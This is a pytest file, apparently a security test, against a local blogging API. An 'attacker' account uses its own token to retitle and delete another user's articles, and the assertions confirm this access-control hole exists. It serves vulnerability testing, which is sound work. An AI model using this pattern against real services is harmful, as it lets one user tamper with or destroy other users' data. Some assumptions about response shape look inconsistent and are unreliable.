import uuid
import requests
import pytest

BASE_URL = "http://127.0.0.1:3000/api"
TIMEOUT = 20  # seconds


def create_user(username: str, email: str, password: str) -> None:
    """Create a new user. Assumes the service exposes POST /users."""
    url = f"{BASE_URL}/users"
    payload = {
        "user": {
            "username": username,
            "email": email,
            "password": password,
        }
    }
    resp = requests.post(url, json=payload, timeout=TIMEOUT)
    # The spec does not define the response for user creation; we only need the call to succeed.
    resp.raise_for_status()


def login_user(email: str, password: str) -> str:
    """Login and return the authentication token."""
    url = f"{BASE_URL}/users/login"
    payload = {
        "user": {
            "email": email,
            "password": password,
        }
    }
    resp = requests.post(url, json=payload, timeout=TIMEOUT)
    resp.raise_for_status()
    data = resp.json()
    return data["user"]["token"]


def create_article(token: str, title: str, description: str, body: str, tag_list=None) -> str:
    """Create an article and return its slug."""
    url = f"{BASE_URL}/articles"
    payload = {
        "article": {
            "title": title,
            "description": description,
            "body": body,
            "tagList": tag_list or [],
        }
    }
    headers = {"Authorization": token}
    resp = requests.post(url, json=payload, headers=headers, timeout=TIMEOUT)
    resp.raise_for_status()
    data = resp.json()
    return data["slug"]


def get_article(slug: str) -> dict:
    """Retrieve an article by slug."""
    url = f"{BASE_URL}/articles/{slug}"
    resp = requests.get(url, timeout=TIMEOUT)
    resp.raise_for_status()
    return resp.json()


def update_article(token: str, slug: str, title: str, description: str, body: str) -> dict:
    """Update an article's title, description, and body."""
    url = f"{BASE_URL}/articles/{slug}"
    payload = {
        "article": {
            "title": title,
            "description": description,
            "body": body,
        }
    }
    headers = {"Authorization": token}
    resp = requests.put(url, json=payload, headers=headers, timeout=TIMEOUT)
    resp.raise_for_status()
    return resp.json()


def delete_article(token: str, slug: str) -> dict:
    """Delete an article."""
    url = f"{BASE_URL}/articles/{slug}"
    headers = {"Authorization": token}
    resp = requests.delete(url, headers=headers, timeout=TIMEOUT)
    resp.raise_for_status()
    return resp.json()


@pytest.mark.timeout(TIMEOUT)
def test_article_update_delete_vulnerability():
    # Unique identifiers to avoid clashes
    unique_id = str(uuid.uuid4())[:8]

    # Create two users
    create_user("owner1", "owner1@test.com", "pass123")
    create_user("attacker1", "attacker1@test.com", "pass123")

    # Login users to obtain tokens
    owner_token = login_user("owner1@test.com", "pass123")
    attacker_token = login_user("attacker1@test.com", "pass123")

    # Owner creates an article
    original_title = f"Original Owner Article {unique_id}"
    original_description = "Original description"
    original_body = "Original body content"
    slug = create_article(owner_token, original_title, original_description, original_body)

    # Verify article exists
    article_data = get_article(slug)
    assert article_data["article"]["title"] == original_title
    assert article_data["article"]["description"] == original_description
    assert article_data["article"]["body"] == original_body

    # Attacker updates the article's title
    hacked_title = f"Hacked By User2 {unique_id}"
    updated_data = update_article(
        attacker_token,
        slug,
        hacked_title,
        original_description,
        original_body,
    )
    # Verify PUT response shows updated title
    assert updated_data["article"]["title"] == hacked_title

    # GET article and verify title changed
    article_after_update = get_article(slug)
    assert article_after_update["article"]["title"] == hacked_title

    # Owner creates a second article to delete
    delete_title = f"Article To Delete {unique_id}"
    delete_description = "Delete description"
    delete_body = "Delete body content"
    delete_slug = create_article(owner_token, delete_title, delete_description, delete_body)

    # Attacker deletes the article
    delete_response = delete_article(attacker_token, delete_slug)
    # The spec indicates DELETE should return 200; response body may be empty
    assert delete_response == {}

    # GET the deleted article and verify it returns 200 with empty object {}
    deleted_article = get_article(delete_slug)
    assert deleted_article == {}
    # Note: The spec for GET after deletion is not explicitly defined; we assume the service returns {}
    # If the service returns a different structure, this assertion may need adjustment.
